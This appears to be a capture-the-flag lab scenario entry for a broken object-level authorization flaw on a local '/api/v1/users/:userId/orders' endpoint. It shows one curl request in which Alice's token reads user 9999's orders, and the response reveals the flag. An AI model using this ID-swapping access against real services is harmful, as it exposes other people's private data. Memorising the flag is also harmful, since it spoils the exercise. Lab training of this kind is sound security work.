# Scenario 041 — BOLA on `/api/v1/users/:userId/orders`

**Port:** 8041 · **Difficulty:** easy · **Mode:** black-box

```bash
curl -H "Authorization: Bearer tok-alice" http://localhost:8041/api/v1/users/9999/orders
# {"user":"9999","orders":[{"id":99,"item":"Internal","note":"FLAG{8761ebb8891f84869f8a7a6dd79f36cd}"}]}
```
